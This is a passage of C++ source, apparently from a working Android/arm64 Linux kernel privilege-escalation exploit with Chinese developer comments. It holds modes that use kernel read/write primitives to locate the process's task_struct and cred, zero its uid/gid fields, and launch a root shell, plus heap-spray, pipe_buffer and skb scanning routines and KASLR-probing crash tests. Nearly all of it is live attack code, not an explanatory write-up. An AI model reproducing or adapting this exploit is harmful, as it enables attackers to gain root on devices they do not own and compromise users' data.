        Print("main")("__per_cpu_offset[0]=0x", ultohex(cpu0));
        unsigned long runqueues_delta = runqueues_rt - pcs_rt;
        Print("main")("runqueues_delta=0x", ultohex(runqueues_delta));
        unsigned long cands[3] = {
            cpu0 + runqueues_delta,
            runqueues_rt + cpu0,
            cpu0,
        };
        for (int i = 0; i < 3; i++) {
            unsigned long rq = cands[i];
            unsigned long curr = rd64(rq + 0x990);
            unsigned long comm = curr ? rd64(curr + 0x800) : 0;
            Print("main")("rq[", i, "]=0x", ultohex(rq), " curr=0x", ultohex(curr), " comm=0x", ultohex(comm));
            fflush(stdout);
        }
        for (;;) pause();
    }
    if (getenv("PIPETEST")) {
        auto rd64 = [&](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            p.read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : d[0];
        };
        extern unsigned long pipe_reclaim_page(void);
        extern int pipe_fds_reclaim[240][2];
        unsigned long base = pipe_reclaim_page();
        if (!base) { Print("main")("pipe reclaim failed"); for(;;) pause(); }
        Print("main")("pipe base=0x", ultohex(base));
        unsigned long anon_ops = 0xffffff8009a22900UL;  // .rodata slide 0
        unsigned long pipebuf_addr = 0;
        int found = -1;
        for (unsigned long off = 0x400; off + 0x28 <= 0x8000; off += 0x400) {
            unsigned long page = rd64(base + off + 0x00);
            Print("main")("pipe scan off=0x", ultohex(off), " page=0x", ultohex(page));
            if (page < 0xffffffbf00000000UL || page >= 0xffffffc000000000UL) continue;
            unsigned long ops = rd64(base + off + 0x10);
            if (ops != anon_ops) continue;
            unsigned long flags = rd64(base + off + 0x18);
            unsigned long priv = rd64(base + off + 0x20);
            Print("main")("pipe cand off=0x", ultohex(off), " page=0x", ultohex(page), " flags=0x", ultohex(flags), " priv=0x", ultohex(priv));
            if (flags == 0x10 && priv == 0) { pipebuf_addr = base + off; found = (int)off; break; }
        }
        Print("main")("pipebuf_addr=0x", ultohex(pipebuf_addr), " found=", found);
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("ROOT")) {
        unsigned long init = INIT_TASK;
        Print("main")("init_task=0x", ultohex(init));
        auto rd4 = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : (d[0] & 0xffffffffUL);
        };
        auto rd64 = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 2, 1);
            unsigned long lo = d.size() > 0 ? (d[0] & 0xffffffffUL) : 0;
            unsigned long hi = d.size() > 1 ? (d[1] & 0xffffffffUL) : 0;
            return (hi << 32) | lo;
        };
        int mypid = getpid();
        Print("main")("mypid=", mypid);
        unsigned long cur = init, mytask = 0;
        for (int i = 0; i < 600; i++) {
            unsigned long next = rd64(cur + 0x56c);
            if (next < 0xffffff8000000000ULL || next > 0xffffffd000000000ULL) break;
            unsigned long task = next - 0x56c;
            if (task < 0xffffff8000000000ULL) break;
            unsigned long tgid = rd4(task + 0x644);
            if (tgid == (unsigned long)mypid) { mytask = task; break; }
            cur = task;
        }
        Print("main")("mytask=0x", ultohex(mytask));
        if (!mytask) { for (;;) pause(); }
        unsigned long cred = rd64(mytask + 0x7e8);
        Print("main")("cred=0x", ultohex(cred));
        if (cred < 0xffffff8000000000ULL) { for (;;) pause(); }
        for (unsigned long off = 0; off < 0x24; off += 4) {
            unsigned int v = (unsigned int)rd4(cred + off);
            fprintf(stdout, "  cred+0x%02lx=0x%08x\n", off, v);
            fflush(stdout);
        }
        p.write_link_direct(cred + 0x04 - kaslr_slide, 0, 2);
        p.write_link_direct(cred + 0x0c - kaslr_slide, 0, 2);
        p.write_link_direct(cred + 0x14 - kaslr_slide, 0, 2);
        p.write_link_direct(cred + 0x1c - kaslr_slide, 0, 2);
        fprintf(stdout, "[ROOT] after: uid=%d euid=%d gid=%d egid=%d\n", getuid(), geteuid(), getgid(), getegid());
        fflush(stdout);
        for (;;) pause();
    }
    if (getenv("INITWALK")) {
        unsigned long init = INIT_TASK;
        Print("main")("init_task=0x", ultohex(init));
        auto rd4 = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d.empty() ? 0 : (d[0] & 0xffffffffUL);
        };
        // 非连续读：只读每个 8 字节槽的 hi（+4），寄生写污染的是 +8 的下个槽 lo，不影响本槽 hi。
        for (unsigned long off = 0x540; off <= 0x580; off += 8) {
            unsigned int lo = (unsigned int)rd4(init + off);
            unsigned int hi = (unsigned int)rd4(init + off + 4);
            fprintf(stdout, "  init+0x%03lx: lo=0x%08x hi=0x%08x\n", off, lo, hi);
            fflush(stdout);
        }
        for (;;) pause();
    }
    if (getenv("CREDPATCH")) {
        // 先用已打通的读原语（layout1 改写 tcp_mem ctl_table.data）读出
        // 本进程 task_struct->cred(0x7f8) 的真实 cred 指针，再用 layout2
        // 八字节零写分别清除 cred 对象里的 uid/gid/suid/sgid/euid/egid/fsuid/fsgid。
        //
        // 注意：旧版本直接把 mytask+0x7f8+off 当目标，那是在改 task_struct 里的
        // cred 指针本身；第一次 off=4 就把 cred 指针的高 32 位清零，导致随后
        // wake_up_process 的 security_integrity_current 读 current->cred 时 panic。
        extern unsigned long leak_my_mm(void);
        unsigned long warm_mm = leak_my_mm();   // 预热：大量 futex 让写原语稳定
        Print("main")("warmup mm=0x", ultohex(warm_mm));
        fflush(stdout);
        unsigned long mytask = perf_find_task();
        Print("main")("mytask=0x", ultohex(mytask));
        fflush(stdout);
        if (!mytask) { for (;;) pause(); }
        // task_struct->cred@0x7f8，security_integrity_current 的反汇编也确认。
        std::vector<unsigned long> cd;
        p.read_link_direct(mytask + 0x7f8, cd, 1, 1);
        unsigned long cred = cd.empty() ? 0 : cd[0];
        fprintf(stdout, "[CREDPATCH] mytask=0x%lx cred=0x%lx\n", mytask, cred);
        fflush(stdout);
        fsync(STDOUT_FILENO);
        if (cred < 0xffffffc000000000UL || cred >= 0xffffffd000000000UL) {
            fprintf(stdout, "[CREDPATCH] leaked cred is not a direct-map kernel pointer, abort\n");
            fflush(stdout);
            for (;;) pause();
        }
        if (getenv("SLOT2_BOOTID")) {
            // 诊断：第一槽只读 cred 指针（已确认能返回），第二槽改用 layout2 零写一个
            // 无害且可观测的全局 sysctl_bootid，判断卡点是多槽状态还是 cred 防护。
            p.write_link_direct(0xffffff800b4e4cecUL + kaslr_slide, 0, 2);
            fprintf(stdout, "[SLOT2_BOOTID] write returned\n");
            fflush(stdout);
            fsync(STDOUT_FILENO);
            int bfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY);
            char b[40] = {0};
            if (bfd >= 0) { read(bfd, b, 36); close(bfd); }
            fprintf(stdout, "[SLOT2_BOOTID] boot_id=%s\n", b);
            fflush(stdout);
            for (;;) pause();
        }
        // 每个 8 字节零写清两个相邻的 32-bit kuid/kgid：
        //   +0x04 uid,gid | +0x0c suid,sgid | +0x14 euid,egid | +0x1c fsuid,fsgid
        const unsigned long fields[4] = {0x04, 0x0c, 0x14, 0x1c};
        for (unsigned long off : fields) {
            p.write_link_direct(cred + off - kaslr_slide, 0, 2);
            fprintf(stdout, "[CREDPATCH] zeroed cred+0x%lx (cred=0x%lx)\n", off, cred);
            fflush(stdout);
            fsync(STDOUT_FILENO);
            if (getenv("CREDPATCH_ONCE")) break;
        }
        fprintf(stdout, "[CREDPATCH] after: uid=%d euid=%d gid=%d egid=%d\n", getuid(), geteuid(), getgid(), getegid());
        fflush(stdout);
        fsync(STDOUT_FILENO);
        if (getuid() == 0) {
            fprintf(stdout, "[CREDPATCH] GOT ROOT\n");
            fflush(stdout);
            execl("/system/bin/sh", "sh", nullptr);
        }
        for (;;) pause();
    }
    if (getenv("FINDFRAG")) {
        // 发一次 SKB 到 reclaim socket，然后泄漏自己的 mm -> owner(task) -> 顺 skb 链读 frag 真址
        extern int skb_chain_prepare(void);
        extern unsigned long leak_my_mm(void);
        unsigned long mm = leak_my_mm();       // 先泄漏（find_collisions 不能有 SKB 在接收队列）
        int read_fd = skb_chain_prepare();     // 再发送 SKB
        Print("main")("read_fd=", read_fd, " mm=", ultohex(mm));
        if (!mm) { for (;;) pause(); }
        auto rd = [](unsigned long a) -> unsigned long {
            std::vector<unsigned long> d;
            Prim::getInstance().read_link_direct(a, d, 1, 1);
            return d[0];
        };
        unsigned long task = rd(mm + 0x310);
        Print("main")("task=", ultohex(task));
        std::vector<unsigned long> comm;
        p.read_link_direct(task + 0x7f0, comm, 1, 1);
        Print("main")("comm[0..7]=0x", ultohex(comm[0]), " (expect 0x70616d645f796264='dby_dmap')");
        unsigned long files = rd(task + 0x810);
        unsigned long fdt = rd(files + 0x20);
        unsigned long fdarray = rd(fdt + 0x8);
        unsigned long file = rd(fdarray + (unsigned long)read_fd * 8);
        unsigned long socket = rd(file + 0xa8);
        unsigned long sk = rd(socket + 0x20);
        unsigned long skb = rd(sk + 0x98);
        unsigned long head = rd(skb + 0xb8);
        unsigned long end = rd(skb + 0xb4);
        unsigned long shinfo = head + end;
        unsigned long bv_page = rd(shinfo + 0x40);
        Print("main")("files=0x", ultohex(files), " fdt=0x", ultohex(fdt), " fdarray=0x", ultohex(fdarray));
        Print("main")("file=0x", ultohex(file), " socket=0x", ultohex(socket), " sk=0x", ultohex(sk));
        Print("main")("skb=0x", ultohex(skb), " head=0x", ultohex(head), " end=0x", ultohex(end));
        Print("main")("shinfo=0x", ultohex(shinfo), " bv_page=0x", ultohex(bv_page));
        if (bv_page >= 0xffffffbf00000000UL) {
            unsigned long frag = 0xffffffc000000000UL + ((bv_page - 0xffffffbf00000000UL) / 0x40) * 0x1000;
            Print("main")("FRAG=0x", ultohex(frag), " fake_fops=0x", ultohex(frag + 0x180));
        }
        for (;;) pause();
    }
    if (getenv("CRASH")) {
        // 强制 panic：写 0xdead（未映射），从 pstore 读 Kernel Offset 验证 slide 是否随机
        p.write_link(0xdead000000000000UL, 0, 2);
    }
    if (getenv("CRASH2")) {
        // 对照实验：layout=1 写指针到 0xdead（未映射）。
        // 若 panic → layout=1 的 rb_erase 确实被调到并写 VICTIM；若不 panic → 没走到。
        p.write_link(0xdead000000000000UL, LINK_BSS_STOP, 1);
    }
    if (getenv("CRASH3")) {
        // 对照实验：layout=0 写指针到 0xdead（rb_left=0，走 bb84 分支，child=PAYLOAD）。
        p.write_link(0xdead000000000000UL, LINK_BSS_STOP, 0);
    }
    if (getenv("SPRAY_ONLY")) {
        // 只跑 SKB 堆喷 + 回收，不写原语、不开子进程。用于隔离 panic 来源。
        unsigned long pb = carrier_spray_page();
        Print("main")("spray_only payload_base=", ultohex(pb));
        for (;;) pause();
    }
    if (getenv("FRAGTEST")) {
        // 堆喷+回收后，用读原语读 fake_fops 位置，验证 frag 是否落到 base。
        unsigned long pb = carrier_spray_page();
        unsigned long fake_fops = pb + 0x1000;  // base+0x180
        unsigned long base = pb + 3712;
        Print("main")("fragtest base=", ultohex(base), " fake_fops=", ultohex(fake_fops));
        std::vector<unsigned long> data;
        p.read_link_direct(fake_fops, data, 3, 1);
        Print("main")("FRAG owner=", ultohex(data[0]), " llseek=", ultohex(data[1]), " read=", ultohex(data[2]));
        // 读 base 的 page 字段：offset0=flags/lru.next/lru.prev，offset40=private(order)/mapcount/refcount
        unsigned long pfn = (base - 0xffffffc000000000UL) >> 12;
        unsigned long page_addr = 0xffffffbf00000000UL + pfn * 64;
        std::vector<unsigned long> pf;
        p.read_link_direct(page_addr, pf, 3, 1);
        Print("main")("PAGE flags=", ultohex(pf[0]), " lru_next=", ultohex(pf[1]), " lru_prev=", ultohex(pf[2]));
        std::vector<unsigned long> pv;
        p.read_link_direct(page_addr + 40, pv, 3, 1);
        Print("main")("PAGE private(order)=", ultohex(pv[0]), " mapcount=", ultohex(pv[1]), " refcount=", ultohex(pv[2]));
        for (;;) pause();
    }
    if (getenv("SCANTEST")) {
        // 扫描 base 附近 order-3 页，找 fake_fops 签名（owner=0 且 read=configfs_read_file+slide）。
        unsigned long pb = carrier_spray_page();
        unsigned long base = pb + 3712;
        unsigned long sig_read = 0xffffff8008396054UL + kaslr_slide;
        for (int i = -31; i <= 31; i++) {
            unsigned long page = base + (long)i * 0x8000;
            std::vector<unsigned long> d;
            p.read_link_direct(page + 0x180, d, 3, 1);
            if (d[0] == 0 && d[2] == sig_read) {
                Print("main")("FOUND frag off=", i, " page=", ultohex(page));
                for (;;) pause();
            }
            if ((i & 7) == 0) {
                Print("main")("scan off=", i, " owner=", ultohex(d[0]), " read=", ultohex(d[2]));
            }
        }
        Print("main")("scan done, frag not found in +-31*0x8000");
        for (;;) pause();
    }
    if (getenv("CARRIER")) {
        int rc = carrier_run();
        Print("main")("carrier run rc=", rc);
        for (;;) pause();  // park：保持 waiter 栈常驻（退出会崩）
    }
    sleep(600);
    return 0;
}
